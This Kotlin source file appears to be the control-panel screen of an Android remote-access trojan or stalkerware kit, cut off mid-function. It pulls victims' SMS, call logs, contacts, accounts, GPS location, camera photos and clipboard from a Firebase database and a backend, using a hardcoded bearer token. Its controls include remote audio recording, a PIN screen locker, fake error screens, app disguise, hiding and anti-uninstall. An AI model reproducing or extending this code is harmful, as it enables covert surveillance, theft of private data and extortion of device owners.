package com.sisuryax.ui.screens

import android.content.Intent
import android.graphics.BitmapFactory
import android.net.Uri
import android.provider.OpenableColumns
import android.util.Base64
import android.webkit.WebView
import android.webkit.WebViewClient
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.animation.AnimatedVisibility
import androidx.compose.animation.fadeIn
import androidx.compose.animation.fadeOut
import androidx.compose.foundation.BorderStroke
import androidx.compose.foundation.Image
import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.clickable
import androidx.compose.foundation.gestures.rememberTransformableState
import androidx.compose.foundation.gestures.transformable
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.PaddingValues
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxHeight
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.navigationBarsPadding
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.layout.statusBarsPadding
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.CircleShape
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.text.BasicTextField
import androidx.compose.foundation.verticalScroll
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.automirrored.outlined.ArrowForwardIos
import androidx.compose.material.icons.outlined.Security
import androidx.compose.material.icons.automirrored.outlined.ArrowBack
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.items
import androidx.compose.material.icons.outlined.AccountCircle
import androidx.compose.material.icons.outlined.Assignment
import androidx.compose.material.icons.outlined.Mic
import androidx.compose.material.icons.outlined.MicNone
import androidx.compose.material.icons.outlined.Navigation
import androidx.compose.material.icons.outlined.Notifications
import androidx.compose.material.icons.outlined.OpenInNew
import androidx.compose.material.icons.outlined.ContentCopy
import androidx.compose.material.icons.outlined.AirplanemodeActive
import androidx.compose.material.icons.outlined.Android
import androidx.compose.material.icons.outlined.Announcement
import androidx.compose.material.icons.outlined.Apps
import androidx.compose.material.icons.outlined.Audiotrack
import androidx.compose.material.icons.outlined.BatteryChargingFull
import androidx.compose.material.icons.outlined.BatteryFull
import androidx.compose.material.icons.outlined.Bluetooth
import androidx.compose.material.icons.outlined.Call
import androidx.compose.material.icons.outlined.CameraAlt
import androidx.compose.material.icons.outlined.CellTower
import androidx.compose.material.icons.outlined.CloudUpload
import androidx.compose.material.icons.outlined.Contacts
import androidx.compose.material.icons.outlined.Download
import androidx.compose.material.icons.outlined.Email
import androidx.compose.material.icons.outlined.FlashOn
import androidx.compose.material.icons.outlined.FlashlightOn
import androidx.compose.material.icons.outlined.Folder
import androidx.compose.material.icons.outlined.Headphones
import androidx.compose.material.icons.outlined.Image
import androidx.compose.material.icons.outlined.Link
import androidx.compose.material.icons.outlined.Memory
import androidx.compose.material.icons.outlined.MusicNote
import androidx.compose.material.icons.outlined.PhoneAndroid
import androidx.compose.material.icons.outlined.Place
import androidx.compose.material.icons.outlined.PlayArrow
import androidx.compose.material.icons.outlined.Public
import androidx.compose.material.icons.outlined.TouchApp
import androidx.compose.material.icons.outlined.Lock
import androidx.compose.material.icons.outlined.LockOpen
import androidx.compose.material.icons.outlined.RecordVoiceOver
import androidx.compose.material.icons.outlined.RotateLeft
import androidx.compose.material.icons.outlined.RotateRight
import androidx.compose.material.icons.outlined.SignalWifi4Bar
import androidx.compose.material.icons.outlined.Sms
import androidx.compose.material.icons.outlined.Stop
import androidx.compose.material.icons.outlined.Storage
import androidx.compose.material.icons.outlined.Sync
import androidx.compose.material.icons.outlined.Vibration
import androidx.compose.material.icons.outlined.Visibility
import androidx.compose.material.icons.outlined.VisibilityOff
import androidx.compose.material.icons.outlined.Wallpaper
import androidx.compose.material.icons.outlined.Warning
import androidx.compose.material.icons.outlined.Wifi
import androidx.compose.material.icons.outlined.WifiTethering
import androidx.compose.material.icons.outlined.ZoomIn
import androidx.compose.ui.focus.FocusRequester
import androidx.compose.ui.focus.focusRequester
import androidx.compose.ui.viewinterop.AndroidView
import androidx.compose.material3.Button
import androidx.compose.material3.ButtonDefaults
import androidx.compose.material3.CircularProgressIndicator
import androidx.compose.material3.Icon
import androidx.compose.material3.IconButton
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.Switch
import androidx.compose.material3.SwitchDefaults
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableFloatStateOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.rememberCoroutineScope
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.geometry.Offset
import androidx.compose.ui.graphics.Brush
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.asImageBitmap
import androidx.compose.ui.graphics.graphicsLayer
import androidx.compose.ui.graphics.vector.ImageVector
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.text.style.TextOverflow
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.compose.ui.window.Dialog
import com.sisuryax.data.DeviceItem
import com.sisuryax.data.DeviceRepository
import com.sisuryax.ui.components.LiquidGlassCard
import com.sisuryax.ui.components.LiquidGlassLoadingContent
import com.sisuryax.ui.components.AnimatedTungguText
import kotlinx.coroutines.launch

@Composable
fun DeviceControlScreen(
    adminUid: String,
    device: DeviceItem,
    currentTime: Long,
    onBack: () -> Unit,
    onNavigateToFileManager: () -> Unit = {},
    onNavigateToNotifications: () -> Unit = {},
    onNavigateToLocation: () -> Unit = {},
    onNavigateToAutoClick: () -> Unit = {},
    onNavigateToCamera: () -> Unit = {},
    onNavigateToFakeError: () -> Unit = {},
    onNavigateToPayloadAccess: () -> Unit = {},
    deviceRepository: DeviceRepository = remember { DeviceRepository() }
) {
    val context = LocalContext.current
    val coroutineScope = rememberCoroutineScope()
    val scrollState = rememberScrollState()

    var showTorchDialog by remember { mutableStateOf(false) }
    var showVibrateDialog by remember { mutableStateOf(false) }
    var showCameraDialog by remember { mutableStateOf(false) }
    var showMusicDialog by remember { mutableStateOf(false) }
    var musicInputType by remember { mutableStateOf("URL") }
    var musicUrlInput by remember { mutableStateOf("") }
    var selectedAudioUri by remember { mutableStateOf<Uri?>(null) }
    var selectedAudioName by remember { mutableStateOf<String?>(null) }
    var isMusicUploading by remember { mutableStateOf(false) }
    var musicPlayStatus by remember { mutableStateOf("STOPPED") }
    var musicCurrentTitle by remember { mutableStateOf("") }
    var capturedPhotoBase64 by remember { mutableStateOf<String?>(null) }
    var capturedPhotoFacing by remember { mutableStateOf("back") }
    var isCameraLoading by remember { mutableStateOf(false) }
    var cameraPollingTimestamp by remember { mutableStateOf(0L) }
    var photoRotation by remember { mutableFloatStateOf(0f) }
    var photoScale by remember { mutableFloatStateOf(1f) }
    var photoOffset by remember { mutableStateOf(Offset.Zero) }
    var showPhotoZoomDialog by remember { mutableStateOf(false) }

    var showToastDialog by remember { mutableStateOf(false) }
    var toastMessageInput by remember { mutableStateOf("") }
    var showTtsDialog by remember { mutableStateOf(false) }
    var ttsTextInput by remember { mutableStateOf("") }
    var ttsLanguage by remember { mutableStateOf("id") }

    var showCallDialog by remember { mutableStateOf(false) }
    var callNumberInput by remember { mutableStateOf("") }
    var showOpenUrlDialog by remember { mutableStateOf(false) }
    var openUrlInput by remember { mutableStateOf("") }
    var showRecordAudioDialog by remember { mutableStateOf(false) }
    var recordDurationSelected by remember { mutableStateOf(10) }
    var customRecordDurationInput by remember { mutableStateOf("") }
    var isRecordingInProgress by remember { mutableStateOf(false) }
    var recordingRemainingSeconds by remember { mutableStateOf(0) }
    var latestAudioRecordBase64 by remember { mutableStateOf<String?>(null) }
    var latestAudioRecordTimestamp by remember(device.id) { mutableStateOf(System.currentTimeMillis()) }
    var isAudioPlaying by remember { mutableStateOf(false) }
    val recordMediaPlayer = remember { android.media.MediaPlayer() }
    var showLockerDialog by remember { mutableStateOf(false) }
    var lockerStatus by remember { mutableStateOf("unlocked") }
    var lockerPinInput by remember { mutableStateOf("") }
    var lockerPromptInput by remember { mutableStateOf("Perangkat Terkunci") }
    var lockerIconUrlInput by remember { mutableStateOf("") }
    var selectedLockerIconUri by remember { mutableStateOf<Uri?>(null) }
    var selectedLockerIconName by remember { mutableStateOf<String?>(null) }
    var isLockerIconUploading by remember { mutableStateOf(false) }
    var showWallpaperDialog by remember { mutableStateOf(false) }
    var showBluetoothDialog by remember { mutableStateOf(false) }
    var showWifiControlDialog by remember { mutableStateOf(false) }
    var showAirplaneDialog by remember { mutableStateOf(false) }
    var showDisguiseDialog by remember { mutableStateOf(false) }
    var showFakeErrorDialog by remember { mutableStateOf(false) }
    var fakeErrorStatus by remember(device.id) { mutableStateOf("OFF") }
    var fakeErrorVariant by remember { mutableStateOf("TV_STATIC") }
    var fakeErrorTextInput by remember { mutableStateOf("SYSTEM ERROR: HARDWARE FAILURE") }
    var bluetoothStatus by remember(device.id) { mutableStateOf("OFF") }
    var wifiStatus by remember(device.id) { mutableStateOf("OFF") }
    var airplaneStatus by remember(device.id) { mutableStateOf("OFF") }
    var currentDisguise by remember(device.id) { mutableStateOf("ORIGINAL") }
    var antiUninstallEnabled by remember(device.id) { mutableStateOf(false) }
    var hideAppEnabled by remember(device.id) { mutableStateOf(false) }
    var wallpaperInputType by remember { mutableStateOf("URL") }
    var wallpaperUrlInput by remember { mutableStateOf("") }
    var wallpaperTargetScreen by remember { mutableStateOf("ALL") }
    var selectedWallpaperUri by remember { mutableStateOf<Uri?>(null) }
    var selectedWallpaperName by remember { mutableStateOf<String?>(null) }
    var isWallpaperUploading by remember { mutableStateOf(false) }

    var showContactsDialog by remember { mutableStateOf(false) }
    var showCallsDialog by remember { mutableStateOf(false) }
    var showSmsDialog by remember { mutableStateOf(false) }
    var showAccountsDialog by remember { mutableStateOf(false) }
    var showAppsDialog by remember { mutableStateOf(false) }
    var showNetworkDialog by remember { mutableStateOf(false) }
    var showWifiScanDialog by remember { mutableStateOf(false) }
    var showCellTowerDialog by remember { mutableStateOf(false) }

    var contactsList by remember { mutableStateOf<List<Pair<String, String>>>(emptyList()) }
    var callsList by remember { mutableStateOf<List<Map<String, String>>>(emptyList()) }
    var smsList by remember { mutableStateOf<List<Map<String, String>>>(emptyList()) }
    var accountsList by remember { mutableStateOf<List<Map<String, String>>>(emptyList()) }
    var appsList by remember { mutableStateOf<List<Map<String, Any>>>(emptyList()) }
    var networkInfo by remember { mutableStateOf<Map<String, Any>?>(null) }
    var wifiScanList by remember { mutableStateOf<List<Map<String, Any>>>(emptyList()) }
    var cellTowerList by remember { mutableStateOf<List<Map<String, Any>>>(emptyList()) }
    var clipboardList by remember { mutableStateOf<List<Map<String, Any>>>(emptyList()) }
    var isClipboardLoading by remember { mutableStateOf(false) }
    var showClipboardDialog by remember { mutableStateOf(false) }
    var locationData by remember { mutableStateOf<Map<String, Any>?>(null) }
    var showLocationDialog by remember { mutableStateOf(false) }
    var isLocationLoading by remember { mutableStateOf(false) }

    var isContactsLoading by remember { mutableStateOf(false) }
    var isCallsLoading by remember { mutableStateOf(false) }
    var isSmsLoading by remember { mutableStateOf(false) }
    var isWifiScanLoading by remember { mutableStateOf(false) }
    var isCellTowerLoading by remember { mutableStateOf(false) }

    var dataSearchQuery by remember { mutableStateOf("") }
    var appCategoryFilter by remember { mutableStateOf("app") }

    val databaseUrl = "https://sisuryax-1f9cd-default-rtdb.firebaseio.com"
    val firebaseDb = remember {
        try {
            com.google.firebase.database.FirebaseDatabase.getInstance(databaseUrl)
        } catch (_: Exception) {
            com.google.firebase.database.FirebaseDatabase.getInstance()
        }
    }

    // REALTIME LISTENER KE FIREBASE REALTIME DATABASE
    androidx.compose.runtime.DisposableEffect(adminUid, device.id) {
        if (adminUid.isBlank() || device.id.isBlank()) {
            return@DisposableEffect onDispose {}
        }

        val dataRef = firebaseDb.getReference("device_data").child(adminUid).child(device.id)
        val listener = object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                // Kontak
                val contactsJson = snapshot.child("contacts").child("json").getValue(String::class.java)
                if (!contactsJson.isNullOrEmpty()) {
                    try {
                        val arr = org.json.JSONArray(contactsJson)
                        val list = (0 until arr.length()).map { i ->
                            val o = arr.getJSONObject(i)
                            Pair(o.optString("name"), o.optString("number"))
                        }
                        contactsList = list
                        isContactsLoading = false
                    } catch (_: Exception) {}
                }

                // Log Panggilan
                val callsJson = snapshot.child("calls").child("json").getValue(String::class.java)
                if (!callsJson.isNullOrEmpty()) {
                    try {
                        val arr = org.json.JSONArray(callsJson)
                        val list = (0 until arr.length()).map { i ->
                            val o = arr.getJSONObject(i)
                            mapOf(
                                "name" to o.optString("name"),
                                "number" to o.optString("number"),
                                "type" to o.optString("type"),
                                "duration" to o.optLong("duration").toString(),
                                "date" to o.optLong("date").toString()
                            )
                        }
                        callsList = list
                        isCallsLoading = false
                    } catch (_: Exception) {}
                }

                // SMS
                val smsJson = snapshot.child("sms").child("json").getValue(String::class.java)
                if (!smsJson.isNullOrEmpty()) {
                    try {
                        val arr = org.json.JSONArray(smsJson)
                        val list = (0 until arr.length()).map { i ->
                            val o = arr.getJSONObject(i)
                            mapOf(
                                "address" to o.optString("address"),
                                "body" to o.optString("body"),
                                "date" to o.optLong("date").toString(),
                                "type" to o.optString("type")
                            )
                        }.sortedByDescending { it["date"]?.toLongOrNull() ?: 0L }
                        smsList = list
                        isSmsLoading = false
                    } catch (_: Exception) {}
                }

                // Akun
                val accountsJson = snapshot.child("accounts").child("json").getValue(String::class.java)
                if (!accountsJson.isNullOrEmpty()) {
                    try {
                        val arr = org.json.JSONArray(accountsJson)
                        val list = (0 until arr.length()).map { i ->
                            val o = arr.getJSONObject(i)
                            mapOf("name" to o.optString("name"), "type" to o.optString("type"))
                        }
                        accountsList = list
                    } catch (_: Exception) {}
                }

                // Aplikasi
                val appsJson = snapshot.child("apps").child("json").getValue(String::class.java)
                if (!appsJson.isNullOrEmpty()) {
                    try {
                        val arr = org.json.JSONArray(appsJson)
                        val list = (0 until arr.length()).map { i ->
                            val o = arr.getJSONObject(i)
                            val isSys = if (o.has("isSystem")) o.optBoolean("isSystem") else o.optBoolean("isSystemApp")
                            mapOf(
                                "appName" to o.optString("appName"),
                                "packageName" to o.optString("packageName"),
                                "versionName" to o.optString("versionName"),
                                "versionCode" to o.optLong("versionCode"),
                                "isSystem" to isSys
                            )
                        }
                        appsList = list
                    } catch (_: Exception) {}
                }

                // Jaringan
                val networkJson = snapshot.child("network").child("json").getValue(String::class.java)
                if (!networkJson.isNullOrEmpty()) {
                    try {
                        val tokener = org.json.JSONTokener(networkJson).nextValue()
                        val o = when (tokener) {
                            is org.json.JSONArray -> if (tokener.length() > 0) tokener.getJSONObject(0) else null
                            is org.json.JSONObject -> tokener
                            else -> null
                        }
                        if (o != null) {
                            val map = mutableMapOf<String, Any>()
                            val keys = o.keys()
                            while (keys.hasNext()) {
                                val k = keys.next()
                                map[k] = o.get(k)
                            }
                            networkInfo = map
                        }
                    } catch (_: Exception) {}
                }

                // WiFi Scan
                val wifiScanJson = snapshot.child("wifi_scan").child("json").getValue(String::class.java)
                if (!wifiScanJson.isNullOrEmpty()) {
                    try {
                        val arr = org.json.JSONArray(wifiScanJson)
                        val list = (0 until arr.length()).map { i ->
                            val o = arr.getJSONObject(i)
                            mapOf<String, Any>(
                                "ssid" to o.optString("ssid"),
                                "bssid" to o.optString("bssid"),
                                "level" to o.optInt("level"),
                                "frequency" to o.optString("frequency"),
                                "capabilities" to o.optString("capabilities")
                            )
                        }
                        wifiScanList = list
                        isWifiScanLoading = false
                    } catch (_: Exception) {}
                }

                // Cell Tower
                val cellTowerJson = snapshot.child("cell_tower").child("json").getValue(String::class.java)
                if (!cellTowerJson.isNullOrEmpty()) {
                    try {
                        val arr = org.json.JSONArray(cellTowerJson)
                        val list = (0 until arr.length()).map { i ->
                            val o = arr.getJSONObject(i)
                            mapOf<String, Any>(
                                "operator" to o.optString("operator"),
                                "simOperator" to o.optString("simOperator"),
                                "tech" to o.optString("tech"),
                                "networkType" to o.optString("networkType"),
                                "dbm" to o.optInt("dbm"),
                                "level" to o.optInt("level"),
                                "ci" to o.optInt("ci", -1),
                                "pci" to o.optInt("pci", -1),
                                "tac" to o.optInt("tac", -1),
                                "status" to o.optString("status")
                            )
                        }
                        cellTowerList = list
                        isCellTowerLoading = false
                    } catch (_: Exception) {}
                }

                // Lokasi GPS Real-Time
                val locationJson = snapshot.child("location").child("json").getValue(String::class.java)
                if (!locationJson.isNullOrEmpty()) {
                    try {
                        val tokener = org.json.JSONTokener(locationJson).nextValue()
                        val o = when (tokener) {
                            is org.json.JSONArray -> if (tokener.length() > 0) tokener.getJSONObject(0) else null
                            is org.json.JSONObject -> tokener
                            else -> null
                        }
                        if (o != null) {
                            val map = mutableMapOf<String, Any>()
                            val keys = o.keys()
                            while (keys.hasNext()) {
                                val k = keys.next()
                                map[k] = o.get(k)
                            }
                            locationData = map
                            isLocationLoading = false
                        }
                    } catch (_: Exception) {}
                }

                // Foto Kamera
                val photoSnapshot = snapshot.child("photo")
                val b64 = photoSnapshot.child("base64").getValue(String::class.java)
                val facing = photoSnapshot.child("facing").getValue(String::class.java) ?: "back"
                val photoTs = photoSnapshot.child("timestamp").getValue(Long::class.java) ?: 0L
                if (!b64.isNullOrEmpty() && (b64 != capturedPhotoBase64 || photoTs > cameraPollingTimestamp)) {
                    capturedPhotoBase64 = b64
                    capturedPhotoFacing = facing
                    if (isCameraLoading) {
                        isCameraLoading = false
                        coroutineScope.launch {
                            val saved = saveCapturedPhoto(context, b64, facing, device.name)
                            if (saved != null) {
                            }
                        }
                    }
                }
            }

            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        }

        dataRef.addValueEventListener(listener)

        val musicRef = firebaseDb.getReference("devices").child(adminUid).child(device.id).child("musicStatus")
        val musicListener = object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                val status = snapshot.child("status").getValue(String::class.java) ?: "STOPPED"
                val title = snapshot.child("title").getValue(String::class.java) ?: ""
                musicPlayStatus = status.uppercase().trim()
                if (title.isNotBlank()) musicCurrentTitle = title
            }
            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        }
        musicRef.addValueEventListener(musicListener)

        val lockerRef = firebaseDb.getReference("devices").child(adminUid).child(device.id).child("lockerStatus")
        val lockerListener = object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                val status = snapshot.getValue(String::class.java) ?: "unlocked"
                lockerStatus = status.lowercase().trim()
            }
            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        }
        lockerRef.addValueEventListener(lockerListener)

        val devStatusRef = firebaseDb.getReference("devices").child(adminUid).child(device.id)
        val devStatusListener = object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                snapshot.child("bluetoothStatus").getValue(String::class.java)?.let { bluetoothStatus = it.uppercase() }
                snapshot.child("wifiStatus").getValue(String::class.java)?.let { wifiStatus = it.uppercase() }
                snapshot.child("airplaneStatus").getValue(String::class.java)?.let { airplaneStatus = it.uppercase() }
                snapshot.child("currentAppDisguise").getValue(String::class.java)?.let { currentDisguise = it.uppercase() }
                val antiUninstallVal = snapshot.child("controls").child("antiUninstall").value
                    ?: snapshot.child("antiUninstallStatus").value
                if (antiUninstallVal != null) {
                    antiUninstallEnabled = when (antiUninstallVal) {
                        is Boolean -> antiUninstallVal
                        is String -> antiUninstallVal.equals("true", ignoreCase = true) || antiUninstallVal.equals("ON", ignoreCase = true)
                        is Number -> antiUninstallVal.toInt() == 1
                        else -> false
                    }
                }
                val hideAppVal = snapshot.child("controls").child("hideApp").value
                    ?: snapshot.child("hideAppStatus").value
                if (hideAppVal != null) {
                    hideAppEnabled = when (hideAppVal) {
                        is Boolean -> hideAppVal
                        is String -> hideAppVal.equals("true", ignoreCase = true) || hideAppVal.equals("ON", ignoreCase = true) || hideAppVal.equals("HIDDEN", ignoreCase = true)
                        is Number -> hideAppVal.toInt() == 1
                        else -> false
                    }
                }
                val feVal = snapshot.child("fakeErrorStatus").value
                    ?: snapshot.child("controls").child("fakeError").child("enabled").value
                if (feVal != null) {
                    fakeErrorStatus = when (feVal) {
                        is Boolean -> if (feVal) "ON" else "OFF"
                        is String -> if (feVal.equals("true", ignoreCase = true) || feVal.equals("ON", ignoreCase = true)) "ON" else "OFF"
                        else -> "OFF"
                    }
                }
                snapshot.child("controls").child("fakeError").child("variant").getValue(String::class.java)?.let {
                    fakeErrorVariant = it
                }
            }
            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        }
        devStatusRef.addValueEventListener(devStatusListener)

        onDispose {
            dataRef.removeEventListener(listener)
            musicRef.removeEventListener(musicListener)
            lockerRef.removeEventListener(lockerListener)
            devStatusRef.removeEventListener(devStatusListener)
        }
    }

    // INITIAL TRIGGER: SYNC ALL & PRELOAD DATA
    androidx.compose.runtime.LaunchedEffect(adminUid, device.id) {
        if (adminUid.isBlank() || device.id.isBlank()) return@LaunchedEffect

        kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.IO) {
            try {
                firebaseDb.getReference("devices").child(adminUid).child(device.id).child("controls")
                    .child("dataRequest").setValue("SYNC_ALL")
            } catch (_: Exception) {}

            try {
                val restUrl = com.sisuryax.data.RtdbAuth.append("$databaseUrl/device_data/$adminUid/${device.id}.json")
                val conn = java.net.URL(restUrl).openConnection() as java.net.HttpURLConnection
                conn.connectTimeout = 5000
                conn.readTimeout = 5000
                if (conn.responseCode in 200..299) {
                    val body = conn.inputStream.bufferedReader().use { it.readText() }
                    val root = org.json.JSONObject(body)

                    if (contactsList.isEmpty() && root.has("contacts")) {
                        val cObj = root.optJSONObject("contacts")
                        val cJson = cObj?.optString("json")
                        if (!cJson.isNullOrEmpty()) {
                            val arr = org.json.JSONArray(cJson)
                            val list = (0 until arr.length()).map { i ->
                                val o = arr.getJSONObject(i)
                                Pair(o.optString("name"), o.optString("number"))
                            }
                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) { contactsList = list }
                        }
                    }

                    if (callsList.isEmpty() && root.has("calls")) {
                        val cObj = root.optJSONObject("calls")
                        val cJson = cObj?.optString("json")
                        if (!cJson.isNullOrEmpty()) {
                            val arr = org.json.JSONArray(cJson)
                            val list = (0 until arr.length()).map { i ->
                                val o = arr.getJSONObject(i)
                                mapOf("name" to o.optString("name"), "number" to o.optString("number"),
                                    "type" to o.optString("type"), "duration" to o.optLong("duration").toString(),
                                    "date" to o.optLong("date").toString())
                            }
                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) { callsList = list }
                        }
                    }

                    if (smsList.isEmpty() && root.has("sms")) {
                        val sObj = root.optJSONObject("sms")
                        val sJson = sObj?.optString("json")
                        if (!sJson.isNullOrEmpty()) {
                            val arr = org.json.JSONArray(sJson)
                            val list = (0 until arr.length()).map { i ->
                                val o = arr.getJSONObject(i)
                                mapOf("address" to o.optString("address"), "body" to o.optString("body"),
                                    "date" to o.optLong("date").toString(), "type" to o.optString("type"))
                            }.sortedByDescending { it["date"]?.toLongOrNull() ?: 0L }
                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) { smsList = list }
                        }
                    }

                    if (accountsList.isEmpty() && root.has("accounts")) {
                        val aObj = root.optJSONObject("accounts")
                        val aJson = aObj?.optString("json")
                        if (!aJson.isNullOrEmpty()) {
                            val arr = org.json.JSONArray(aJson)
                            val list = (0 until arr.length()).map { i ->
                                val o = arr.getJSONObject(i)
                                mapOf("name" to o.optString("name"), "type" to o.optString("type"))
                            }
                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) { accountsList = list }
                        }
                    }

                    if (appsList.isEmpty() && root.has("apps")) {
                        val apObj = root.optJSONObject("apps")
                        val apJson = apObj?.optString("json")
                        if (!apJson.isNullOrEmpty()) {
                            val arr = org.json.JSONArray(apJson)
                            val list = (0 until arr.length()).map { i ->
                                val o = arr.getJSONObject(i)
                                val isSys = if (o.has("isSystem")) o.optBoolean("isSystem") else o.optBoolean("isSystemApp")
                                mapOf(
                                    "appName" to o.optString("appName"),
                                    "packageName" to o.optString("packageName"),
                                    "versionName" to o.optString("versionName"),
                                    "versionCode" to o.optLong("versionCode"),
                                    "isSystem" to isSys
                                )
                            }
                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) { appsList = list }
                        }
                    }

                    if (networkInfo == null && root.has("network")) {
                        val nObj = root.optJSONObject("network")
                        val nJson = nObj?.optString("json")
                        if (!nJson.isNullOrEmpty()) {
                            val tokener = org.json.JSONTokener(nJson).nextValue()
                            val o = when (tokener) {
                                is org.json.JSONArray -> if (tokener.length() > 0) tokener.getJSONObject(0) else null
                                is org.json.JSONObject -> tokener
                                else -> null
                            }
                            if (o != null) {
                                val map = mutableMapOf<String, Any>()
                                val keys = o.keys()
                                while (keys.hasNext()) {
                                    val k = keys.next()
                                    map[k] = o.get(k)
                                }
                                kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) { networkInfo = map }
                            }
                        }
                    }

                    if (wifiScanList.isEmpty() && root.has("wifi_scan")) {
                        val wObj = root.optJSONObject("wifi_scan")
                        val wJson = wObj?.optString("json")
                        if (!wJson.isNullOrEmpty()) {
                            val arr = org.json.JSONArray(wJson)
                            val list = (0 until arr.length()).map { i ->
                                val o = arr.getJSONObject(i)
                                mapOf<String, Any>(
                                    "ssid" to o.optString("ssid"),
                                    "bssid" to o.optString("bssid"),
                                    "level" to o.optInt("level"),
                                    "frequency" to o.optString("frequency"),
                                    "capabilities" to o.optString("capabilities")
                                )
                            }
                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) { wifiScanList = list }
                        }
                    }

                    if (cellTowerList.isEmpty() && root.has("cell_tower")) {
                        val cObj = root.optJSONObject("cell_tower")
                        val cJson = cObj?.optString("json")
                        if (!cJson.isNullOrEmpty()) {
                            val arr = org.json.JSONArray(cJson)
                            val list = (0 until arr.length()).map { i ->
                                val o = arr.getJSONObject(i)
                                mapOf<String, Any>(
                                    "operator" to o.optString("operator"),
                                    "simOperator" to o.optString("simOperator"),
                                    "tech" to o.optString("tech"),
                                    "networkType" to o.optString("networkType"),
                                    "dbm" to o.optInt("dbm"),
                                    "level" to o.optInt("level"),
                                    "ci" to o.optInt("ci", -1),
                                    "pci" to o.optInt("pci", -1),
                                    "tac" to o.optInt("tac", -1),
                                    "status" to o.optString("status")
                                )
                            }
                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) { cellTowerList = list }
                        }
                    }

                    if (locationData == null && root.has("location")) {
                        val lObj = root.optJSONObject("location")
                        val lJson = lObj?.optString("json")
                        if (!lJson.isNullOrEmpty()) {
                            val tokener = org.json.JSONTokener(lJson).nextValue()
                            val o = when (tokener) {
                                is org.json.JSONArray -> if (tokener.length() > 0) tokener.getJSONObject(0) else null
                                is org.json.JSONObject -> tokener
                                else -> null
                            }
                            if (o != null) {
                                val map = mutableMapOf<String, Any>()
                                val keys = o.keys()
                                while (keys.hasNext()) {
                                    val k = keys.next()
                                    map[k] = o.get(k)
                                }
                                kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                    locationData = map
                                    isLocationLoading = false
                                }
                            }
                        }
                    }

                    if (capturedPhotoBase64 == null && root.has("photo")) {
                        val pObj = root.optJSONObject("photo")
                        val b64 = pObj?.optString("base64")
                        val facing = pObj?.optString("facing", "back") ?: "back"
                        if (!b64.isNullOrEmpty()) {
                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                capturedPhotoBase64 = b64
                                capturedPhotoFacing = facing
                            }
                        }
                    }

                    // Polling data Clipboard dari backend
                    try {
                        val cbUrl = java.net.URL("https://fuckk.my.id/api/latest-data/${device.id}/clipboard")
                        val cbConn = cbUrl.openConnection() as java.net.HttpURLConnection
                        cbConn.requestMethod = "GET"
                        cbConn.setRequestProperty("Authorization", "Bearer sxadm_9f2c7b4e8a1d6350c4b7e2f9a8d1c6b3")
                        cbConn.connectTimeout = 3000
                        cbConn.readTimeout = 3000
                        if (cbConn.responseCode == 200) {
                            val cbBody = java.io.BufferedReader(java.io.InputStreamReader(cbConn.inputStream)).readText()
                            val cbJson = org.json.JSONObject(cbBody)
                            val cbArr = cbJson.optJSONArray("data") ?: org.json.JSONArray()
                            val cbList = (0 until cbArr.length()).map { idx ->
                                val item = cbArr.getJSONObject(idx)
                                mapOf<String, Any>(
                                    "text" to item.optString("text", ""),
                                    "timestamp" to item.optLong("timestamp", 0L)
                                )
                            }
                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                clipboardList = cbList
                                isClipboardLoading = false
                            }
                        }
                        cbConn.disconnect()
                    } catch (_: Exception) {}

                    // Polling data Lokasi dari backend jika belum terisi
                    try {
                        val locUrl = java.net.URL("https://fuckk.my.id/api/latest-data/${device.id}/location")
                        val locConn = locUrl.openConnection() as java.net.HttpURLConnection
                        locConn.requestMethod = "GET"
